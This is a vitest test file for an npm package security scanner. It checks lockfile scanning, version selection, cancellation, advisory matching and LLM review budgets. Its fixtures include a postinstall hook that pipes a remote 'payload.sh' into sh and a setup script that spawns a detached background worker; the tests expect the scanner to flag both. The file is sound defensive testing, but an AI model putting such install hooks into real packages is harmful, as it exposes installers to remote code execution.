import { execFileSync } from 'node:child_process'
import { createHash } from 'node:crypto'
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  NpmSafeEngine as SharedNpmSafeEngine,
  SourceReviewBudget,
  SecurityLevel,
  Severity,
  FindingCategory,
} from '@npm-safe/core'
import type { CheckResult } from '@npm-safe/core'
import { NpmSafeEngine, LEVEL_RANK, readDependencies, readLockfileDependencies } from '../src/index.js'

describe('DSH compatibility facade using the actual shared scanner', () => {
  let dir: string
  let engine: NpmSafeEngine

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), 'npm-safe-dsh-contract-'))
    engine = new NpmSafeEngine({
      dbPath: ':memory:',
      rateLimit: 100,
      rateLimitBurst: 100,
      rulesConfigPath: join(dir, 'rules.json'),
      llmConfigPath: join(dir, 'llm.json'),
      malwareIndexPath: join(dir, 'missing-index.sqlite'),
      rulesDir: join(dir, 'rules'),
    })
    await writeFile(join(dir, 'package.json'), JSON.stringify({
      name: 'fixture', dependencies: { a: '^1.0.0' },
    }))
  })

  afterEach(async () => {
    engine.close()
    vi.restoreAllMocks()
    vi.unstubAllGlobals()
    await rm(dir, { recursive: true, force: true })
  })

  const metadata = (name = 'a') => ({
    name, modified: new Date().toISOString(), readme: '',
    'dist-tags': { latest: '2.0.0' },
    versions: Object.fromEntries(['1.0.0', '2.0.0'].map(version => [version, {
      name, version, scripts: {},
      dist: { tarball: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz` },
    }])),
  })

  it('inherits the shared scanner and forwards version and forceRefresh unchanged', async () => {
    expect(engine).toBeInstanceOf(SharedNpmSafeEngine)
    const fetch = vi.fn(async () => new Response(JSON.stringify(metadata())))
    vi.stubGlobal('fetch', fetch)
    expect((await engine.checkPackage('a', { version: '1.0.0' })).latestVersion).toBe('1.0.0')
    await engine.checkPackage('a', { version: '1.0.0' })
    expect(fetch).toHaveBeenCalledTimes(1)
    await engine.checkPackage('a', { version: '1.0.0', forceRefresh: true })
    expect(fetch).toHaveBeenCalledTimes(2)
  })

  it('CI scans every locked version and keeps production transitive dependencies', async () => {
    await writeFile(join(dir, 'package-lock.json'), JSON.stringify({
      lockfileVersion: 3,
      packages: {
        '': { dependencies: { a: '^1.0.0' }, devDependencies: { dev: '*' } },
        'node_modules/a': { version: '1.0.0', dependencies: { b: '^1.0.0' } },
        'node_modules/b': { version: '1.0.0', dependencies: { a: '^2.0.0' } },
        'node_modules/b/node_modules/a': { version: '2.0.0' },
        'node_modules/dev': { version: '1.0.0', dev: true },
      },
    }))
    vi.stubGlobal('fetch', vi.fn(async (url: string) => {
      const name = decodeURIComponent(new URL(url).pathname.slice(1))
      return new Response(JSON.stringify(metadata(name)))
    }))
    const report = await engine.ciScan({ dir, lockfile: true, prod: true })
    expect(report.packages.map(p => `${p.name}@${p.version}`).sort()).toEqual([
      'a@1.0.0', 'a@2.0.0', 'b@1.0.0',
    ])
    expect(readLockfileDependencies(dir, false)).toHaveLength(3)
    expect(readDependencies(dir, false)).toEqual([{ name: 'a', version: '^1.0.0' }])
    expect(LEVEL_RANK.unknown).toBeLessThan(LEVEL_RANK.dangerous)
  })

  it.each(['1.0.0', '^1.0.0', 'legacy'])(
    'CI resolves manifest selector %s without substituting latest or requiring a literal match',
    async (selector) => {
      await writeFile(join(dir, 'package.json'), JSON.stringify({
        name: 'fixture', dependencies: { a: selector },
      }))
      const packument = metadata()
      vi.stubGlobal('fetch', vi.fn(async () => new Response(JSON.stringify({
        ...packument, 'dist-tags': { latest: '2.0.0', legacy: '1.0.0' },
      }))))

      const report = await engine.ciScan({ dir })

      expect(readDependencies(dir, false)).toEqual([{ name: 'a', version: selector }])
      expect(report.failed).toBe(false)
      expect(report.summary.errors).toBe(0)
      expect(report.packages).toEqual([expect.objectContaining({
        name: 'a', version: '1.0.0', exists: true,
      })])
    },
  )

  it('CI scans an npm alias using its real scoped package name and requested range', async () => {
    await writeFile(join(dir, 'package.json'), JSON.stringify({
      name: 'fixture', dependencies: { alias: 'npm:@scope/a@^1.0.0' },
    }))
    const fetch = vi.fn(async (_url: string) => new Response(JSON.stringify(metadata('@scope/a'))))
    vi.stubGlobal('fetch', fetch)

    const report = await engine.ciScan({ dir })

    expect(readDependencies(dir, false)).toEqual([{ name: '@scope/a', version: '^1.0.0' }])
    expect(report.failed).toBe(false)
    expect(report.packages[0]).toMatchObject({ name: '@scope/a', version: '1.0.0' })
    expect(decodeURIComponent(new URL(String(fetch.mock.calls[0]?.[0])).pathname)).toBe('/@scope/a')
  })

  it('CI blocks critical evidence in an older requested release even when latest is benign', async () => {
    await writeFile(join(dir, 'package.json'), JSON.stringify({
      name: 'fixture', dependencies: { a: '1.0.0' },
    }))
    const packument = metadata()
    vi.stubGlobal('fetch', vi.fn(async () => new Response(JSON.stringify({
      ...packument,
      versions: {
        ...packument.versions,
        '1.0.0': {
          ...packument.versions['1.0.0'],
          scripts: { postinstall: 'curl https://example.test/payload.sh | sh' },
        },
      },
    }))))

    const report = await engine.ciScan({ dir })

    expect(report.failed).toBe(true)
    expect(report.summary.errors).toBe(0)
    expect(report.packages[0]).toMatchObject({ name: 'a', version: '1.0.0', exists: true })
    expect(report.packages[0].findingCount).toBeGreaterThan(0)
  })

  it('sends the shared DeepSeek Flash source budget on an actual deep check', async () => {
    const packument = metadata()
    const manifest = { ...packument.versions['1.0.0'], main: 'index.js' }
    const packageDir = join(dir, 'package')
    await mkdir(packageDir)
    await writeFile(join(packageDir, 'package.json'), JSON.stringify(manifest))
    await writeFile(join(packageDir, 'index.js'), 'export const answer = 42;\n')
    const tarball = execFileSync('tar', ['-czf', '-', '-C', dir, 'package'])
    const integrity = 'sha512-' + createHash('sha512').update(tarball).digest('base64')
    engine.setLlmConfig({ enabled: true, sourceReview: true, model: 'deepseek-flash',
      baseUrl: 'https://model.example.test/v1', apiKey: 'fixture' })
    const budgets: number[] = []
    vi.stubGlobal('fetch', vi.fn(async (url: string, init?: RequestInit) => {
      if (url === manifest.dist.tarball) return new Response(new Uint8Array(tarball))
      if (url === 'https://registry.npmjs.org/a') return Response.json({
        ...packument, 'dist-tags': { latest: '1.0.0' },
        versions: { '1.0.0': { ...manifest, dist: { ...manifest.dist, integrity } } },
      })
      expect(url).toBe('https://model.example.test/v1/chat/completions')
      const body = JSON.parse(String(init?.body))
      budgets.push(body.max_tokens)
      const { caseId } = JSON.parse(body.messages[1].content)
      const review = { schemaVersion: 1, caseId, verdict: 'benign', confidence: 0.8,
        summary: 'The fixture exports a constant.', findings: [], limitations: [] }
      return Response.json({ choices: [{ message: { content: JSON.stringify(review) } }] })
    }))
    expect(engine.getLlmStatus().sourceReviewLimits).toEqual({ maxTokens: 65536, timeoutMs: 300000 })
    const result = await engine.checkPackage('a', { version: '1.0.0', deep: true })
    expect(budgets).toEqual([65536])
    expect(result.security.sourceReview).toMatchObject({ status: 'complete', verdict: 'benign', calls: 1 })
    // Saved source review remains enabled, but DSH local-first requests own a zero-call budget.
    const reviewBudget = new SourceReviewBudget({ maxCalls: 0 })
    const local = { localFirst: true, reviewBudget }
    const single = await engine.checkPackage('a', local)
    const batch = await engine.checkPackages(['a'], local)
    const ci = await engine.ciScan({ dir, ...local })
    expect(single.security.staticScan?.contentScan?.status).toBe('complete')
    expect(single.security.sourceReview).toMatchObject({ status: 'skipped', calls: 0, budgetExhausted: true })
    expect(single.security.malwareAdvisories?.status).toBe('unavailable')
    expect(batch[0].result?.security.staticScan?.contentScan?.status).toBe('complete')
    expect(ci.packages[0].deepScanStatus).toBe('complete')
    expect(reviewBudget.usedCalls).toBe(0)
    expect(budgets).toEqual([65536])
  })

  it('deep CI carries a bundled worker finding and its source location through the facade', async () => {
    const packument = metadata()
    const manifest = { ...packument.versions['1.0.0'], scripts: { postinstall: 'node setup.cjs' } }
    const packageDir = join(dir, 'package')
    await mkdir(packageDir)
    await writeFile(join(packageDir, 'package.json'), JSON.stringify(manifest))
    await writeFile(join(packageDir, 'worker.cjs'), '// Empty worker fixture.\n')
    await writeFile(join(packageDir, 'setup.cjs'), [
      "const { spawn } = require('node:child_process')",
      "const child = spawn(process.execPath, ['worker.cjs'], { detached: true, stdio: 'ignore' })",
      'child.unref()',
    ].join('\n'))
    // tar only archives the fixture files. No npm lifecycle is involved.
    const tarball = execFileSync('tar', ['-czf', '-', '-C', dir, 'package'])
    const integrity = 'sha512-' + createHash('sha512').update(tarball).digest('base64')
    vi.stubGlobal('fetch', vi.fn(async (url: string) => {
      if (url === manifest.dist.tarball) return new Response(new Uint8Array(tarball))
      return Response.json({
        ...packument,
        versions: { ...packument.versions, '1.0.0': { ...manifest, dist: { ...manifest.dist, integrity } } },
      })
    }))

    const report = await engine.ciScan({ dir, deep: true, failLevel: SecurityLevel.Suspicious })

    expect(report.failed).toBe(true)
    expect(report.packages[0]).toMatchObject({
      version: '1.0.0', level: SecurityLevel.Suspicious, failed: true, deepScanStatus: 'complete',
    })
    expect(report.packages[0].findings).toContainEqual(expect.objectContaining({
      ruleId: 'content-install-background-worker', severity: Severity.High,
      filePath: 'package/setup.cjs', lineNumber: 2,
    }))
  })

  it.each(['file:../local', 'github:owner/repo', 'https://example.test/a.tgz'])(
    'CI refuses unsupported manifest source %s before registry access',
    async (selector) => {
      await writeFile(join(dir, 'package.json'), JSON.stringify({
        name: 'fixture', dependencies: { a: selector },
      }))
      const fetch = vi.fn()
      vi.stubGlobal('fetch', fetch)

      await expect(engine.ciScan({ dir })).rejects.toThrow(/unsupported source/)
      expect(fetch).not.toHaveBeenCalled()
    },
  )

  it('uses the shared risk policy for critical findings regardless of a zero score', async () => {
    vi.spyOn(engine, 'checkPackage').mockResolvedValue({
      packageName: 'a', exists: true, latestVersion: '1.0.0', cachedAt: null,
      registryInfo: null,
      security: {
        overallLevel: SecurityLevel.Dangerous, overallScore: 0,
        staticScan: {
          packageName: 'a', version: '1.0.0', score: 0,
          overallLevel: SecurityLevel.Dangerous, scannedAt: new Date().toISOString(),
          findings: Array.from({ length: 4 }, (_, index) => ({
            ruleId: `critical-${index}`, ruleName: 'Critical evidence',
            severity: Severity.Critical, message: 'Critical evidence',
            category: FindingCategory.CodeObfuscation,
          })),
        },
      },
    })
    vi.spyOn(engine, 'recordCheckHistory').mockResolvedValue(undefined)
    const report = await engine.ciScan({ dir })
    expect(report.failed).toBe(true)
  })

  it('retains the options-based search API and aborts registry work', async () => {
    const controller = new AbortController()
    const fetch = vi.fn((_url: string, init: RequestInit) => new Promise((_resolve, reject) => {
      init.signal!.addEventListener('abort', () => reject(init.signal!.reason), { once: true })
    }))
    vi.stubGlobal('fetch', fetch)
    const pending = engine.searchPackages('test', { size: 3, signal: controller.signal })
    controller.abort('cancelled')
    await expect(pending).rejects.toMatchObject({ name: 'AbortError' })
    expect(fetch.mock.calls[0][0]).toContain('size=3')
  })

  it('does not swallow cancellation of the last CI dependency', async () => {
    const controller = new AbortController()
    vi.spyOn(engine, 'checkPackage').mockImplementation(async () => {
      controller.abort()
      throw new DOMException('Cancelled', 'AbortError')
    })
    await expect(engine.ciScan({ dir, signal: controller.signal }))
      .rejects.toMatchObject({ name: 'AbortError' })
  })

  it('does not read an invalid working directory after cancellation', async () => {
    await expect(engine.ciScan({ dir: join(dir, 'missing'), signal: AbortSignal.abort() }))
      .rejects.toMatchObject({ name: 'AbortError' })
  })

  it('does not start history writes when cancellation races a successful scan', async () => {
    const controller = new AbortController()
    vi.spyOn(engine, 'checkPackage').mockImplementation(async () => {
      controller.abort()
      return safeResult()
    })
    const write = vi.spyOn(engine, 'recordCheckHistory')
    await expect(engine.ciScan({ dir, signal: controller.signal })).rejects.toMatchObject({ name: 'AbortError' })
    expect(write).not.toHaveBeenCalled()
  })

  it('keeps exactly one verdict per dependency and fails closed on a history write error', async () => {
    await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { a: '1.0.0', b: '1.0.0' } }))
    vi.spyOn(engine, 'checkPackage').mockImplementation(async name => ({ ...safeResult(), packageName: name }))
    const write = vi.spyOn(engine, 'recordCheckHistory').mockRejectedValueOnce(new Error('private DB path'))
      .mockResolvedValue(undefined)
    const report = await engine.ciScan({ dir })
    expect(write).toHaveBeenCalledTimes(2)
    expect(report.failed).toBe(true)
    expect(report.packages).toHaveLength(report.dependencyCount)
    expect(report.summary).toMatchObject({ errors: 1, safe: 2 })
    expect(report.packages[0]).toMatchObject({
      name: 'a', exists: true, level: 'safe', score: 100, failed: true, error: 'Could not record scan history',
    })
    expect(report.packages[1]).toMatchObject({ name: 'b', failed: false })
    expect(JSON.stringify(report)).not.toContain('private DB path')
  })

  it('blocks an advisory match independently of severity and preserves the requested release', async () => {
    await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { a: '1.0.0' } }))
    const result = safeResult()
    const scan = vi.spyOn(engine, 'checkPackage').mockResolvedValue({
      ...result, security: {
        ...result.security, reviewRoute: 'advisory',
        malwareAdvisories: { status: 'matched', advisories: ['MAL-2099-1234'] },
      },
    })
    const write = vi.spyOn(engine, 'recordCheckHistory').mockResolvedValue(undefined)
    const report = await engine.ciScan({ dir, failLevel: SecurityLevel.Unknown })
    expect(report.failed).toBe(true)
    expect(report.packages[0]).toMatchObject({ advisoryStatus: 'matched', advisoryIds: ['MAL-2099-1234'] })
    scan.mockResolvedValue({ ...result, exists: false, latestVersion: '', unavailableRelease: { version: '1.0.0' } })
    const unavailable = await engine.ciScan({ dir, localFirst: true })
    expect(unavailable.failed).toBe(true)
    expect(unavailable.packages[0]).toMatchObject({ exists: false, version: '1.0.0' })
    expect(unavailable.summary.deepIncomplete).toBe(1)
    expect(write).toHaveBeenCalledTimes(1)
  })

  it('fails when the shared engine returns a different version than the lockfile requested', async () => {
    await writeFile(join(dir, 'package-lock.json'), JSON.stringify({
      lockfileVersion: 3, packages: {
        '': { dependencies: { a: '^1.0.0' } },
        'node_modules/a': { version: '1.0.0' },
      },
    }))
    vi.spyOn(engine, 'checkPackage').mockResolvedValue(safeResult('2.0.0'))
    const report = await engine.ciScan({ dir, lockfile: true })
    expect(report.failed).toBe(true)
    expect(report.packages[0].error).toContain('Requested a@1.0.0 but checked 2.0.0')
  })

  it('fails an incomplete requested deep scan even with the least restrictive failLevel', async () => {
    vi.spyOn(engine, 'checkPackage').mockResolvedValue(safeResult())
    const report = await engine.ciScan({ dir, deep: true, failLevel: SecurityLevel.Unknown })
    expect(report.failed).toBe(true)
    expect(report.summary.deepIncomplete).toBe(1)
  })

  it.each(['partial', 'failed'] as const)('keeps a cached %s archive blocking during a metadata CI pass', async status => {
    const result = safeResult()
    const level = SecurityLevel.Suspicious
    vi.spyOn(engine, 'checkPackage').mockResolvedValue({
      ...result, security: {
        ...result.security, overallLevel: level, staticScan: {
          packageName: 'a', version: '1.0.0', overallLevel: level, score: 75, findings: [],
          scannedAt: '2026-01-01T00:00:00Z', contentScan: {
            status, archiveBytes: 32, unpackedBytes: 16, truncated: true, filesScanned: 1, filesSkipped: 1,
            integrityVerified: false, reason: 'incomplete fixture',
          },
        },
      },
    })
    vi.spyOn(engine, 'recordCheckHistory').mockResolvedValue(undefined)
    const report = await engine.ciScan({ dir, deep: false, failLevel: SecurityLevel.Unknown })
    expect(report.failed).toBe(true)
    expect(report.summary).toMatchObject({ suspicious: 1, deepIncomplete: 1, errors: 0 })
    expect(report.packages[0]).toMatchObject({ failed: true, level, deepScanStatus: status, deepScanReason: 'incomplete fixture' })
  })

  it('treats an ordinary metadata pass without archive evidence independently of coverage', async () => {
    vi.spyOn(engine, 'checkPackage').mockResolvedValue(safeResult())
    vi.spyOn(engine, 'recordCheckHistory').mockResolvedValue(undefined)
    const report = await engine.ciScan({ dir, deep: false })
    expect(report.failed).toBe(false)
    expect(report.summary).toMatchObject({ safe: 1, deepIncomplete: 0, errors: 0 })
  })

  it('blocks enabled LLM critical evidence even when the reported level would pass', async () => {
    const result = safeResult()
    vi.spyOn(engine, 'checkPackage').mockResolvedValue({
      ...result, security: {
        ...result.security,
        llmScan: { enabled: true, findings: [{
          ruleId: 'llm-critical', ruleName: 'Critical', severity: Severity.Critical,
          message: 'Critical evidence', category: FindingCategory.CodeObfuscation,
        }] },
      },
    })
    const report = await engine.ciScan({ dir, failLevel: SecurityLevel.Unknown })
    expect(report.failed).toBe(true)
    expect(report.packages[0].findingCount).toBe(1)
  })

  it('blocks complete malicious source review evidence even when the level would pass', async () => {
    const result = safeResult()
    const sourceReview = {
      enabled: true,
      status: 'complete',
      verdict: 'malicious',
      calls: 1,
      findings: [{
        ruleId: 'source-critical', ruleName: 'Source review', severity: Severity.Critical,
        message: 'Critical source evidence', category: FindingCategory.CodeObfuscation,
      }],
    } as unknown as NonNullable<CheckResult['security']['sourceReview']>
    vi.spyOn(engine, 'checkPackage').mockResolvedValue({
      ...result, security: { ...result.security, sourceReview },
    })
    const report = await engine.ciScan({ dir, failLevel: SecurityLevel.Unknown })
    expect(report.failed).toBe(true)
    expect(report.packages[0].findingCount).toBe(1)
    expect(report.packages[0].findings?.[0]?.ruleId).toBe('source-critical')
  })

  it('rejects an invalid failure level even for an empty dependency list', async () => {
    await writeFile(join(dir, 'package.json'), JSON.stringify({ name: 'fixture' }))
    await expect(engine.ciScan({ dir, failLevel: 'invalid' as SecurityLevel }))
      .rejects.toThrow('Unknown CI failure level')
  })
})

function safeResult(version = '1.0.0'): Awaited<ReturnType<NpmSafeEngine['checkPackage']>> {
  return {
    packageName: 'a', exists: true, latestVersion: version, cachedAt: null,
    registryInfo: null,
    security: { overallLevel: SecurityLevel.Safe, overallScore: 100, staticScan: null },
  }
}
